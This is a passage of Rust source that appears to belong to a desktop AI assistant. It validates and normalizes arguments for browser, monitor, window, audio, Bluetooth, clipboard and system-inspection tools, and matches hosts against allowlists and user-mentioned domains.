    let clean = host.trim().trim_end_matches('.').to_ascii_lowercase();
    let ip_candidate = clean
        .strip_prefix('[')
        .and_then(|s| s.strip_suffix(']'))
        .unwrap_or(&clean);
    if ip_candidate.parse::<IpAddr>().is_ok() {
        return (clean, None);
    }

    let labels: Vec<&str> = clean.split('.').filter(|l| !l.is_empty()).collect();
    if labels.len() <= 1 {
        return (clean, None);
    }

    let n = labels.len();
    let tail2 = format!("{}.{}", labels[n - 2], labels[n - 1]);
    if n >= 3 && MULTI_PART_SUFFIXES.contains(&tail2.as_str()) {
        let sld = labels[n - 3].to_string();
        let registrable = format!("{sld}.{tail2}");
        (registrable, Some(sld))
    } else {
        let sld = labels[n - 2].to_string();
        (tail2, Some(sld))
    }
}

fn normalize_allowlist_host(raw: &str) -> String {
    raw.trim()
        .trim_start_matches("*.")
        .trim_start_matches('.')
        .trim_end_matches('.')
        .to_ascii_lowercase()
}

fn host_matches_allowlist(host: &str, allowed_hosts: &[String]) -> bool {
    for raw in allowed_hosts {
        let entry = normalize_allowlist_host(raw);
        if entry.is_empty() {
            continue;
        }
        if host == entry || host.ends_with(&format!(".{entry}")) {
            return true;
        }
    }
    false
}

fn host_matches_approved_hosts(host: &str, approved_hosts: &[String]) -> bool {
    for raw in approved_hosts {
        let entry = normalize_allowlist_host(raw);
        if entry.is_empty() {
            continue;
        }
        if host == entry {
            return true;
        }
        // Only allow subdomain matching for multi-label non-IP registrable domains
        // (never single-label hosts like "com"/"localhost", IP literals like "127.0.0.1"
        // or "[::1]", or shared multi-part public/hosting suffixes like "github.io").
        let unbracketed = entry
            .strip_prefix('[')
            .and_then(|s| s.strip_suffix(']'))
            .unwrap_or(&entry);
        let allow_subdomain_wildcard = entry.contains('.')
            && unbracketed.parse::<IpAddr>().is_err()
            && !MULTI_PART_SUFFIXES.contains(&entry.as_str());
        if allow_subdomain_wildcard && host.ends_with(&format!(".{entry}")) {
            return true;
        }
    }
    false
}

fn transcript_mentions_domain(
    transcript: &str,
    host: &str,
    registrable: &str,
    sld_label: Option<&str>,
) -> bool {
    let lower = transcript.to_ascii_lowercase();
    let dot_normalized = lower.replace(" dot ", ".");

    if contains_bounded_domain(&lower, host)
        || contains_bounded_domain(&lower, registrable)
        || contains_bounded_domain(&dot_normalized, host)
        || contains_bounded_domain(&dot_normalized, registrable)
    {
        return true;
    }

    if let Some(sld) = sld_label {
        if sld.len() >= 3 && !is_generic_url_stopword(sld) {
            let matches_word = lower
                .split(|c: char| !(c.is_ascii_alphanumeric() || c == '-'))
                .any(|tok| tok == sld);
            if matches_word {
                return true;
            }
        }
    }

    false
}

fn contains_bounded_domain(haystack: &str, needle: &str) -> bool {
    if needle.is_empty() {
        return false;
    }
    let bytes = haystack.as_bytes();
    let mut offset = 0;
    while let Some(pos) = haystack[offset..].find(needle) {
        let start = offset + pos;
        let end = start + needle.len();
        let before_ok = start == 0 || !is_host_boundary_char(bytes[start - 1]);
        let after_ok = if end == bytes.len() {
            true
        } else if bytes[end] == b'.' {
            end + 1 == bytes.len() || !bytes[end + 1].is_ascii_alphanumeric()
        } else {
            !is_host_boundary_char(bytes[end])
        };
        if before_ok && after_ok {
            return true;
        }
        offset = start + 1;
    }
    false
}

fn is_host_boundary_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.')
}

fn is_generic_url_stopword(word: &str) -> bool {
    matches!(
        word,
        "the"
            | "and"
            | "for"
            | "that"
            | "this"
            | "with"
            | "from"
            | "open"
            | "link"
            | "page"
            | "site"
            | "web"
            | "url"
            | "http"
            | "https"
            | "www"
            | "com"
            | "org"
            | "net"
            | "app"
            | "tab"
            | "window"
            | "browser"
            | "clipboard"
            | "copy"
            | "copied"
            | "paste"
            | "read"
            | "check"
            | "search"
            | "find"
            | "show"
            | "get"
            | "help"
            | "what"
            | "how"
            | "why"
            | "please"
            | "orca"
            | "hey"
            | "summarize"
            | "booking"
    )
}

pub fn origin_from_url(url: &str) -> String {
    Url::parse(url)
        .ok()
        .filter(|u| matches!(u.scheme(), "http" | "https"))
        .map(|u| u.origin().ascii_serialization())
        .unwrap_or_default()
}

pub(crate) fn parse_optional_finite_f64(args: &Value, key: &str) -> Result<Option<f64>, String> {
    match args.get(key) {
        None | Some(Value::Null) => Ok(None),
        Some(v) => v
            .as_f64()
            .filter(|n| n.is_finite())
            .map(Some)
            .ok_or_else(|| format!("argument '{key}' must be a finite number")),
    }
}

fn parse_u8_strict(s: &str, min: u8, max: u8) -> Option<u8> {
    if s.is_empty() || !s.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let val = s.parse::<u8>().ok()?;
    if (min..=max).contains(&val) {
        Some(val)
    } else {
        None
    }
}

pub(crate) fn required_i64(args: &Value, key: &str) -> Result<i64, String> {
    args.get(key)
        .and_then(Value::as_i64)
        .ok_or_else(|| format!("missing or invalid integer argument '{key}'"))
}

pub(crate) fn required_str<'a>(args: &'a Value, key: &str) -> Result<&'a str, String> {
    args.get(key)
        .and_then(Value::as_str)
        .ok_or_else(|| format!("missing or invalid string argument '{key}'"))
}

pub(crate) fn required_nonempty_str<'a>(args: &'a Value, key: &str) -> Result<&'a str, String> {
    args.get(key)
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| format!("missing or invalid string argument '{key}'"))
}

pub(crate) fn optional_str<'a>(args: &'a Value, key: &str) -> Option<&'a str> {
    args.get(key)
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

// ============================================================================
// Pure Browser, Vision, OS, Memory, and File Tool Validators
// ============================================================================

/// Validates and normalizes `browser_media` RPC arguments (`action` + optional `value`).
pub fn validate_browser_media_args(
    action: &str,
    value: Option<f64>,
) -> Result<(&'static str, Option<f64>), String> {
    let norm = action.trim().to_ascii_lowercase();
    let require_finite = |name: &str| -> Result<f64, String> {
        let Some(v) = value else {
            return Err(format!(
                "browser_media action '{name}' requires a numeric 'value'"
            ));
        };
        if !v.is_finite() {
            return Err(format!(
                "browser_media '{name}' value must be a finite number"
            ));
        }
        Ok(v)
    };
    match norm.as_str() {
        "volume_set" => Ok((
            "volume_set",
            Some(require_finite("volume_set")?.clamp(0.0, 100.0)),
        )),
        "volume_adjust" => Ok((
            "volume_adjust",
            Some(require_finite("volume_adjust")?.clamp(-100.0, 100.0)),
        )),
        "mute" => Ok(("mute", None)),
        "unmute" => Ok(("unmute", None)),
        "toggle_mute" => Ok(("toggle_mute", None)),
        "play" => Ok(("play", None)),
        "pause" => Ok(("pause", None)),
        "toggle_play" => Ok(("toggle_play", None)),
        "fullscreen" => Ok(("fullscreen", None)),
        "exit_fullscreen" => Ok(("exit_fullscreen", None)),
        "toggle_fullscreen" => Ok(("toggle_fullscreen", None)),
        "seek_relative" => Ok((
            "seek_relative",
            Some(require_finite("seek_relative")?.clamp(-86_400.0, 86_400.0)),
        )),
        "speed" => Ok(("speed", Some(require_finite("speed")?.clamp(0.25, 4.0)))),
        "status" => Ok(("status", None)),
        other => Err(format!(
            "invalid browser_media action '{other}': expected one of volume_set, volume_adjust, mute, unmute, toggle_mute, play, pause, toggle_play, fullscreen, exit_fullscreen, toggle_fullscreen, seek_relative, speed, status"
        )),
    }
}

/// Validates and normalizes `browser_tab_control` RPC action names.
pub fn validate_browser_tab_control_action(action: &str) -> Result<&'static str, String> {
    match action.trim().to_ascii_lowercase().as_str() {
        "close_tab" => Ok("close_tab"),
        "go_back" => Ok("go_back"),
        "go_forward" => Ok("go_forward"),
        "reload_tab" => Ok("reload_tab"),
        "duplicate_tab" => Ok("duplicate_tab"),
        "pin_tab" => Ok("pin_tab"),
        "unpin_tab" => Ok("unpin_tab"),
        "mute_tab" => Ok("mute_tab"),
        "unmute_tab" => Ok("unmute_tab"),
        other => Err(format!(
            "invalid browser_tab_control action '{other}': expected one of close_tab, go_back, go_forward, reload_tab, duplicate_tab, pin_tab, unpin_tab, mute_tab, unmute_tab"
        )),
    }
}

/// Validates optional `target` argument for `screen_inspect` (`"active_window"` | `"monitor"`,
/// defaulting to `ScreenTarget::ActiveWindow`).
pub fn validate_screen_target(raw: Option<&str>) -> Result<ScreenTarget, String> {
    match raw
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("active_window")
        .to_ascii_lowercase()
        .as_str()
    {
        "active_window" | "window" => Ok(ScreenTarget::ActiveWindow),
        "monitor" | "screen" | "display" | "fullscreen" => Ok(ScreenTarget::Monitor),
        other => Err(format!(
            "invalid screen_inspect target '{other}': expected 'active_window' or 'monitor'"
        )),
    }
}

/// Validates a `web_search` query (`1..=300` chars, no control chars).
pub fn validate_web_search_query(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err("web_search query cannot be empty".to_string());
    }
    if trimmed.contains('\0') {
        return Err("web_search query contains disallowed NUL bytes".to_string());
    }
    let cleaned: String = trimmed
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if cleaned.is_empty() {
        return Err("web_search query cannot be empty".to_string());
    }
    let char_len = cleaned.chars().count();
    if char_len > MAX_WEB_SEARCH_QUERY_CHARS {
        return Err(format!(
            "web_search query is too long ({char_len} chars; max {MAX_WEB_SEARCH_QUERY_CHARS})"
        ));
    }
    Ok(cleaned)
}

/// Pure dry-run argument validator for `screen_inspect`.
pub fn validate_screen_inspect_args(args: &Value) -> Result<String, String> {
    let target = validate_screen_target(args.get("target").and_then(Value::as_str))?;
    Ok(format!(
        "Dry-run: inspected {} screenshot.",
        target.as_str()
    ))
}

/// Pure dry-run argument validator for `web_search`.
pub fn validate_web_search_args(args: &Value) -> Result<String, String> {
    let raw = args
        .get("query")
        .and_then(Value::as_str)
        .ok_or_else(|| "missing or invalid string argument 'query'".to_string())?;
    let query = validate_web_search_query(raw)?;
    Ok(format!("Dry-run: searched the web for '{query}'."))
}

/// Strict monitor connector name validator (`^[A-Za-z0-9._][A-Za-z0-9._-]*$`, no leading `-`,
/// max 64 chars) preventing Lua string injection and CLI option flag injection.
pub fn is_valid_monitor_connector(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 64
        && !name.starts_with('-')
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

pub(crate) fn normalize_monitor_selector_keyword(raw: &str) -> String {
    let lower = raw.trim().to_ascii_lowercase();
    let without_prefix = lower
        .strip_prefix("the ")
        .or_else(|| lower.strip_prefix("my "))
        .unwrap_or(&lower)
        .trim();
    without_prefix
        .strip_suffix(" monitor")
        .or_else(|| without_prefix.strip_suffix(" display"))
        .or_else(|| without_prefix.strip_suffix(" screen"))
        .unwrap_or(without_prefix)
        .trim()
        .to_string()
}

pub(crate) fn validate_monitor_selector(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 64 || trimmed.chars().any(|c| c.is_control()) {
        return Err(format!("invalid monitor selector '{raw}'"));
    }
    let norm = normalize_monitor_selector_keyword(trimmed);
    match norm.as_str() {
        "external" | "secondary" | "second" | "2nd" | "outer" => Ok("external monitor".to_string()),
        "internal" | "laptop" | "builtin" | "built-in" | "built_in" => {
            Ok("internal monitor".to_string())
        }
        "primary" | "main" | "first" | "1st" => Ok("primary monitor".to_string()),
        "focused" | "current" | "active" => Ok("focused monitor".to_string()),
        "center" | "middle" => Ok("center monitor".to_string()),
        "left" | "leftmost" | "l" => Ok("left monitor".to_string()),
        "right" | "rightmost" | "r" => Ok("right monitor".to_string()),
        "top" | "up" | "above" | "u" => Ok("upper monitor".to_string()),
        "bottom" | "down" | "below" | "d" => Ok("lower monitor".to_string()),
        "next" | "other" | "alternate" | "+1" => Ok("next monitor".to_string()),
        "prev" | "previous" | "-1" => Ok("previous monitor".to_string()),
        _ if is_valid_monitor_connector(trimmed) => Ok(format!("monitor {trimmed}")),
        _ => Err(format!(
            "invalid monitor selector '{trimmed}': expected 'external', 'secondary', 'internal', 'primary', 'focused', 'center', 'left', 'right', 'top', 'bottom', 'next', 'other', 'prev', or a valid connector name"
        )),
    }
}

/// Validates monitor scale values (`"up"`, `"down"`, or finite numeric `0.5..=4.0`).
pub fn validate_monitor_scale_value(val: &Value) -> Result<MonitorScaleArg, String> {
    if let Some(n) = val.as_f64() {
        if n.is_finite() && (0.5..=4.0).contains(&n) {
            return Ok(MonitorScaleArg::Numeric(n));
        }
        return Err(format!(
            "monitor scale must be between 0.5 and 4.0, got {n}"
        ));
    }
    let raw = val
        .as_str()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| {
            "monitor scale 'value' must be 'up', 'down', or a number between 0.5 and 4.0"
                .to_string()
        })?;
    let lower = raw.to_ascii_lowercase();
    match lower.as_str() {
        "up" | "increase" | "bigger" | "larger" => Ok(MonitorScaleArg::Up),
        "down" | "decrease" | "smaller" => Ok(MonitorScaleArg::Down),
        _ => {
            let trimmed = raw.strip_suffix('x').unwrap_or(raw);
            let parsed = trimmed
                .parse::<f64>()
                .map_err(|_| format!("invalid monitor scale '{raw}'"))?;
            if parsed.is_finite() && (0.5..=4.0).contains(&parsed) {
                Ok(MonitorScaleArg::Numeric(parsed))
            } else {
                Err(format!(
                    "monitor scale must be between 0.5 and 4.0, got '{raw}'"
                ))
            }
        }
    }
}

pub(crate) fn setting_state(args: &Value) -> Result<&'static str, String> {
    // Old routine steps have empty arguments and mean toggle. Never
    // silently turn a malformed on/off request into an inversion.
    if args
        .as_object()
        .is_some_and(|a| a.keys().any(|key| key != "state"))
    {
        return Err("Only a state of on, off or toggle is supported.".into());
    }
    let raw = args
        .get("state")
        .map(|v| v.as_str().ok_or("Setting state must be a string."))
        .transpose()?;
    validate_toggle_state(raw)
}

fn validate_setting_dry_run(args: &Value) -> Result<String, String> {
    setting_state(args).map(|state| format!("Dry-run: requested {state}."))
}

pub(crate) fn validate_toggle_state(raw: Option<&str>) -> Result<&'static str, String> {
    match raw
        .map(str::trim)
        .unwrap_or("toggle")
        .to_ascii_lowercase()
        .as_str()
    {
        "on" | "enable" => Ok("on"),
        "off" | "disable" => Ok("off"),
        "toggle" => Ok("toggle"),
        other => Err(format!(
            "invalid state '{other}': expected 'on', 'off', or 'toggle'"
        )),
    }
}

/// Pure dry-run argument validator for `monitor_control`.
pub fn validate_monitor_control_args(args: &Value) -> Result<String, String> {
    let action = required_nonempty_str(args, "action")?.to_ascii_lowercase();
    match action.as_str() {
        "list" => Ok("Dry-run: listed connected monitors.".to_string()),
        "swap_sides" => Ok("Dry-run: swapped monitor sides.".to_string()),
        "arrange" => {
            let dir = optional_str(args, "direction").unwrap_or("swap");
            match dir.to_ascii_lowercase().as_str() {
                "swap" | "swap_sides" | "flip" | "reverse" | "left_to_right" | "right_to_left"
                | "left" | "left_of" | "right" | "right_of" | "above" | "top" | "below"
                | "bottom" => {}
                other => return Err(format!("invalid monitor arrange direction '{other}'")),
            }
            if let Some(sel) = optional_str(args, "monitor") {
                validate_monitor_selector(sel)?;
            }
            if let Some(rel) = optional_str(args, "relative_to") {
                validate_monitor_selector(rel)?;
            }
            Ok(format!("Dry-run: arranged monitors ({dir})."))
        }
        "scale" => {
            let val = args
                .get("value")
                .ok_or_else(|| "missing required argument 'value' for monitor scale".to_string())?;
            let parsed = validate_monitor_scale_value(val)?;
            if let Some(sel) = optional_str(args, "monitor") {
                let label = validate_monitor_selector(sel)?;
                Ok(format!("Dry-run: updated {label} scale ({parsed:?})."))
            } else {
                Ok(format!("Dry-run: updated monitor scale ({parsed:?})."))
            }
        }
        "mirror" => {
            let state = validate_toggle_state(optional_str(args, "state"))?;
            Ok(format!("Dry-run: set monitor mirroring to {state}."))
        }
        "internal" => {
            let state = validate_toggle_state(optional_str(args, "state"))?;
            Ok(format!("Dry-run: set internal laptop display to {state}."))
        }
        "focus" => {
            let sel = optional_str(args, "monitor")
                .or_else(|| optional_str(args, "direction"))
                .ok_or_else(|| {
                    "missing required argument 'monitor' or 'direction' for monitor focus"
                        .to_string()
                })?;
            let label = validate_monitor_selector(sel)?;
            Ok(format!("Dry-run: focused {label}."))
        }
        other => Err(format!(
            "invalid monitor_control action '{other}': expected 'list', 'swap_sides', 'arrange', 'scale', 'mirror', 'internal', or 'focus'"
        )),
    }
}

pub(crate) fn validate_cardinal_direction(
    raw: &str,
) -> Result<(&'static str, &'static str), String> {
    match raw.trim().to_ascii_lowercase().as_str() {
        "left" | "l" => Ok(("l", "left")),
        "right" | "r" => Ok(("r", "right")),
        "up" | "u" => Ok(("u", "up")),
        "down" | "d" => Ok(("d", "down")),
        other => Err(format!(
            "invalid direction '{other}': expected 'left', 'right', 'up', or 'down'"
        )),
    }
}

/// Validates & computes `(dx, dy)` pixel deltas for `window_arrange(action="resize")`.
pub fn plan_window_resize(
    direction: &str,
    pixels: Option<i64>,
) -> Result<(i64, i64, &'static str), String> {
    let px = pixels
        .unwrap_or(DEFAULT_WINDOW_RESIZE_PX)
        .clamp(MIN_WINDOW_RESIZE_PX, MAX_WINDOW_RESIZE_PX);
    match direction.trim().to_ascii_lowercase().as_str() {
        "wider" | "expand_horizontal" | "broader" => Ok((px, 0, "wider")),
        "narrower" | "shrink_horizontal" | "thinner" => Ok((-px, 0, "narrower")),
        "taller" | "expand_vertical" | "higher" => Ok((0, px, "taller")),
        "shorter" | "shrink_vertical" => Ok((0, -px, "shorter")),
        other => Err(format!(
            "invalid resize direction '{other}': expected 'wider', 'narrower', 'taller', or 'shorter'"
        )),
    }
}

pub(crate) fn extract_monitor_selector_arg(args: &Value) -> Result<&str, String> {
    optional_str(args, "monitor")
        .or_else(|| optional_str(args, "target"))
        .or_else(|| optional_str(args, "direction"))
        .ok_or_else(|| "missing required string argument 'monitor'".to_string())
}

/// Pure dry-run argument validator for `window_arrange`.
pub fn validate_window_arrange_args(args: &Value) -> Result<String, String> {
    let action = required_nonempty_str(args, "action")?.to_ascii_lowercase();
    match action.as_str() {
        "tile_pair" => {
            let a = validate_app_name(required_nonempty_str(args, "app_a")?)?;
            let b = validate_app_name(required_nonempty_str(args, "app_b")?)?;
            if let Some(ws) = args.get("workspace").and_then(Value::as_i64) {
                validate_hypr_workspace_id(ws)?;
            }
            Ok(format!("Dry-run: tiled {a} and {b} side by side."))
        }
        "gather_all" => {
            if let Some(ws) = args.get("workspace").and_then(Value::as_i64) {
                validate_hypr_workspace_id(ws)?;
            }
            Ok("Dry-run: gathered all windows onto target workspace.".to_string())
        }
        "move_to_monitor" => {
            let mon_sel = extract_monitor_selector_arg(args)?;
            let mon_label = validate_monitor_selector(mon_sel)?;
            let target_label = match optional_str(args, "app_name") {
                Some(app) => validate_app_name(app)?,
                None => "active window".to_string(),
            };
            Ok(format!("Dry-run: moved {target_label} to {mon_label}."))
        }
        "move_app" => {
            let app = validate_app_name(required_nonempty_str(args, "app_name")?)?;
            let explicit_ws = args.get("workspace").and_then(Value::as_i64);
            let mon_sel = optional_str(args, "monitor").or_else(|| optional_str(args, "target"));
            if let (None, Some(sel)) = (explicit_ws, mon_sel) {
                let mon_label = validate_monitor_selector(sel)?;
                return Ok(format!("Dry-run: moved {app} to {mon_label}."));
            }
            let ws = validate_hypr_workspace_id(explicit_ws.ok_or_else(|| {
                "missing or invalid integer argument 'workspace' (or string argument 'monitor')"
                    .to_string()
            })?)?;
            Ok(format!("Dry-run: moved {app} to workspace {ws}."))
        }
        "move_dir" => {
            let (_, label) = validate_cardinal_direction(required_nonempty_str(args, "direction")?)?;
            Ok(format!("Dry-run: moved active window {label}."))
        }
        "swap_dir" => {
            let (_, label) = validate_cardinal_direction(required_nonempty_str(args, "direction")?)?;
            Ok(format!("Dry-run: swapped active window {label}."))
        }
        "set_floating" => Ok("Dry-run: set active window to floating mode.".to_string()),
        "set_tiled" => Ok("Dry-run: set active window to tiled mode.".to_string()),
        "toggle_floating" => Ok("Dry-run: toggled window floating state.".to_string()),
        "pop_out" => Ok("Dry-run: toggled window pop-out.".to_string()),
        "toggle_gaps" => Ok("Dry-run: toggled window gaps.".to_string()),
        "minimize" => Ok("Dry-run: minimized active window.".to_string()),
        "resize" => {
            let dir = required_nonempty_str(args, "direction")?;
            let px = args.get("pixels").and_then(Value::as_i64);
            let (_, _, label) = plan_window_resize(dir, px)?;
            Ok(format!("Dry-run: resized active window {label}."))
        }
        other => Err(format!(
            "invalid window_arrange action '{other}': expected 'tile_pair', 'gather_all', 'move_to_monitor', 'move_app', 'move_dir', 'swap_dir', 'set_floating', 'set_tiled', 'toggle_floating', 'pop_out', 'toggle_gaps', 'minimize', or 'resize'"
        )),
    }
}

/// Pure dry-run argument validator for `audio_device`.
pub fn validate_audio_device_args(args: &Value) -> Result<String, String> {
    let action = required_nonempty_str(args, "action")?.to_ascii_lowercase();
    match action.as_str() {
        "list" => Ok("Dry-run: listed audio output devices.".to_string()),
        "switch_next" => Ok("Dry-run: switched to next audio output.".to_string()),
        "set_output" => {
            let dev = required_nonempty_str(args, "device")?;
            if dev.len() > 120 || dev.chars().any(|c| c.is_control()) {
                return Err(format!("invalid audio device query '{dev}'"));
            }
            Ok(format!("Dry-run: switched audio output to {dev}."))
        }
        "switch_input" => Ok("Dry-run: switched audio input device.".to_string()),
        other => Err(format!(
            "invalid audio_device action '{other}': expected 'list', 'switch_next', 'set_output', or 'switch_input'"
        )),
    }
}

/// Pure dry-run argument validator for `bluetooth_control`.
pub fn validate_bluetooth_control_args(args: &Value) -> Result<String, String> {
    let action = required_nonempty_str(args, "action")?.to_ascii_lowercase();
    match action.as_str() {
        "status" => Ok("Dry-run: checked Bluetooth status.".to_string()),
        "power_on" => Ok("Dry-run: turned Bluetooth on.".to_string()),
        "power_off" => Ok("Dry-run: turned Bluetooth off.".to_string()),
        "power_toggle" => Ok("Dry-run: toggled Bluetooth power.".to_string()),
        "list" => Ok("Dry-run: listed Bluetooth devices.".to_string()),
        "connect" => {
            let dev = required_nonempty_str(args, "device")?;
            if dev.len() > 120 || dev.chars().any(|c| c.is_control()) {
                return Err(format!("invalid Bluetooth device query '{dev}'"));
            }
            Ok(format!("Dry-run: connected Bluetooth device {dev}."))
        }
        "disconnect" => {
            let dev = required_nonempty_str(args, "device")?;
            if dev.len() > 120 || dev.chars().any(|c| c.is_control()) {
                return Err(format!("invalid Bluetooth device query '{dev}'"));
            }
            Ok(format!("Dry-run: disconnected Bluetooth device {dev}."))
        }
        other => Err(format!(
            "invalid bluetooth_control action '{other}': expected 'status', 'power_on', 'power_off', 'power_toggle', 'list', 'connect', or 'disconnect'"
        )),
    }
}

/// Validates keyboard brightness argument (`"up"`, `"down"`, `"mute"`/`"off"`, `"restore"`,
/// `"cycle"`, or `"0%"..="100%"`).
pub fn validate_keyboard_brightness_value(raw: &str) -> Result<KeyboardBrightnessArg, String> {
    let trimmed = raw.trim();
    match trimmed.to_ascii_lowercase().as_str() {
        "up" | "raise" | "brighter" => Ok(KeyboardBrightnessArg::Up),
        "down" | "lower" | "dimmer" => Ok(KeyboardBrightnessArg::Down),
        "cycle" => Ok(KeyboardBrightnessArg::Cycle),
        "mute" | "off" | "0%" | "0" => Ok(KeyboardBrightnessArg::Off),
        "restore" | "on" => Ok(KeyboardBrightnessArg::Restore),
        _ => {
            let num_str = trimmed.strip_suffix('%').ok_or_else(|| {
                format!(
                    "invalid keyboard brightness '{trimmed}': expected 'up', 'down', 'mute', 'off', 'restore', 'cycle', or '0%'..'100%'"
                )
            })?;
            if num_str.is_empty() || !num_str.bytes().all(|b| b.is_ascii_digit()) {
                return Err(format!(
                    "invalid keyboard brightness percentage '{trimmed}'"
                ));
            }
            let pct = num_str
                .parse::<u8>()
                .ok()
                .filter(|&n| n <= 100)
                .ok_or_else(|| format!("keyboard brightness must be 0%-100%, got '{trimmed}'"))?;
            if pct == 0 {
                Ok(KeyboardBrightnessArg::Off)
            } else {
                Ok(KeyboardBrightnessArg::Percent(pct))
            }
        }
    }
}

pub(crate) fn validate_power_profile_arg(raw: Option<&str>) -> Result<&'static str, String> {
    match raw
        .map(str::trim)
        .unwrap_or("status")
        .to_ascii_lowercase()
        .as_str()
    {
        "status" | "get" | "current" => Ok("status"),
        "power-saver" | "powersaver" | "power_saver" | "saver" | "battery" => Ok("power-saver"),
        "balanced" | "normal" => Ok("balanced"),
        "performance" | "perf" | "high" => Ok("performance"),
        other => Err(format!(
            "invalid power profile '{other}': expected 'status', 'power-saver', 'balanced', or 'performance'"
        )),
    }
}

pub(crate) fn validate_screenrecord_mode(raw: Option<&str>) -> Result<&'static str, String> {
    match raw
        .map(str::trim)
        .unwrap_or("toggle")
        .to_ascii_lowercase()
        .as_str()
    {
        "toggle" => Ok("toggle"),
        "start" => Ok("start"),
        "stop" => Ok("stop"),
        other => Err(format!(
            "invalid screenrecord mode '{other}': expected 'toggle', 'start', or 'stop'"
        )),
    }
}

/// Pure dry-run argument validator for `omarchy_utility`.
pub fn validate_omarchy_utility_args(args: &Value) -> Result<String, String> {
    let action = required_nonempty_str(args, "action")?.to_ascii_lowercase();
    match action.as_str() {
        "screenrecord" => {
            let mode = validate_screenrecord_mode(optional_str(args, "mode"))?;
            Ok(format!("Dry-run: screen recording ({mode})."))
        }
        "wallpaper_next" => Ok("Dry-run: switched to next wallpaper.".to_string()),
        "power_profile" => {
            let profile = validate_power_profile_arg(optional_str(args, "profile"))?;
            Ok(format!("Dry-run: power profile ({profile})."))
        }
        "weather" => Ok("Dry-run: checked local weather.".to_string()),
        "network_status" => Ok("Dry-run: checked network status.".to_string()),
        "keyboard_brightness" => {
            let val = required_nonempty_str(args, "value")?;
            validate_keyboard_brightness_value(val)?;
            Ok(format!("Dry-run: adjusted keyboard brightness ({val})."))
        }
        "reminder_clear" => Ok("Dry-run: cleared active reminders.".to_string()),
        "system_suspend" => Err(
            "system_suspend is not allowed via omarchy_utility; use the explicit system_suspend tool."
                .to_string(),
        ),
        other => Err(format!(
            "invalid omarchy_utility action '{other}': expected 'screenrecord', 'wallpaper_next', 'power_profile', 'weather', 'network_status', 'keyboard_brightness', or 'reminder_clear'"
        )),
    }
}

fn validate_omarchy_utility_non_suspend(args: &Value) -> Result<String, String> {
    if args
        .get("action")
        .and_then(Value::as_str)
        .map(str::trim)
        .is_some_and(|a| a.eq_ignore_ascii_case("system_suspend"))
    {
        return Err(
            "Policy denied: 'system_suspend' is not permitted via omarchy_utility; use the dedicated explicit-only 'system_suspend' command."
                .to_string(),
        );
    }
    validate_omarchy_utility_args(args)
}

fn is_disallowed_clipboard_control_char(c: char) -> bool {
    match c {
        '\n' | '\r' | '\t' => false,
        '\x00'..='\x1f' | '\x7f' | '\u{0080}'..='\u{009f}' => true,
        _ => false,
    }
}

/// Validates text for `write_clipboard` (non-empty, `<= 64 KiB`, zero NUL bytes, and no
/// disallowed ASCII/C1 control chars while keeping `\n`, `\r`, and `\t`).
pub fn validate_clipboard_write_text(raw: &str) -> Result<&str, String> {
    if raw.is_empty() {
        return Err("clipboard text cannot be empty".to_string());
    }
    if raw.len() > MAX_WRITE_CLIPBOARD_BYTES {
        return Err(format!(
            "clipboard text exceeds maximum size of {} bytes",
            MAX_WRITE_CLIPBOARD_BYTES
        ));
    }
    if raw.contains('\0') {
        return Err("clipboard text cannot contain NUL bytes".to_string());
    }
    if raw.chars().any(is_disallowed_clipboard_control_char) {
        return Err(
            "clipboard text contains disallowed control characters (only newline, carriage return, and tab are allowed)"
                .to_string(),
        );
    }
    Ok(raw)
}

/// Pure dry-run argument validator for `write_clipboard`.
pub fn validate_write_clipboard_args(args: &Value) -> Result<String, String> {
    let raw = args
        .get("text")
        .and_then(Value::as_str)
        .ok_or_else(|| "missing or invalid string argument 'text'".to_string())?;
    let validated = validate_clipboard_write_text(raw)?;
    Ok(format!(
        "Dry-run: copied {} bytes to clipboard.",
        validated.len()
    ))
}

/// Pure dry-run argument validator for `system_inspect`.
pub fn validate_system_inspect_args(args: &Value) -> Result<String, String> {
    let probe = required_nonempty_str(args, "probe")?.to_ascii_lowercase();
    match probe.as_str() {
        "top_processes" => {
            let sort = optional_str(args, "sort")
                .unwrap_or("cpu")
                .to_ascii_lowercase();
            if !matches!(sort.as_str(), "cpu" | "memory" | "mem") {
                return Err(format!(
                    "invalid top_processes sort '{sort}': expected 'cpu' or 'memory'"
                ));
            }
            Ok(format!("Dry-run: inspected top processes by {sort}."))
        }
        "listening_ports" => Ok("Dry-run: inspected listening network ports.".to_string()),
        "git_status" => Ok("Dry-run: inspected git status under ~/Work.".to_string()),
        "git_log" => Ok("Dry-run: inspected git log under ~/Work.".to_string()),
        "failed_services" => Ok("Dry-run: inspected failed systemd services.".to_string()),
        "recent_files" => {
            let scope = optional_str(args, "scope").unwrap_or("downloads");
            match scope.trim().to_ascii_lowercase().as_str() {
                "downloads" | "screenshots" | "documents" | "work" => {}
                other => {
                    return Err(format!(
                        "invalid recent_files scope '{other}': expected 'downloads', 'screenshots', 'documents', or 'work'"
                    ));
                }
            }
            Ok(format!("Dry-run: inspected recent files in {scope}."))
        }
        other => Err(format!(
            "invalid system_inspect probe '{other}': expected 'top_processes', 'listening_ports', 'git_status', 'git_log', 'failed_services', or 'recent_files'"
        )),
    }
}

/// Parses optional `window` argument for `get_usage_metrics`.
pub fn parse_usage_window_arg(raw: Option<&str>) -> Result<(Option<u32>, &'static str), String> {
    match raw
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("today")
        .to_ascii_lowercase()
        .as_str()
    {
        "today" | "1" | "1d" | "day" => Ok((Some(1), "today")),
        "7d" | "7" | "week" | "weekly" => Ok((Some(7), "7d")),
        "30d" | "30" | "month" | "monthly" => Ok((Some(30), "30d")),
        "all" | "0" | "all_time" | "all-time" => Ok((None, "all")),
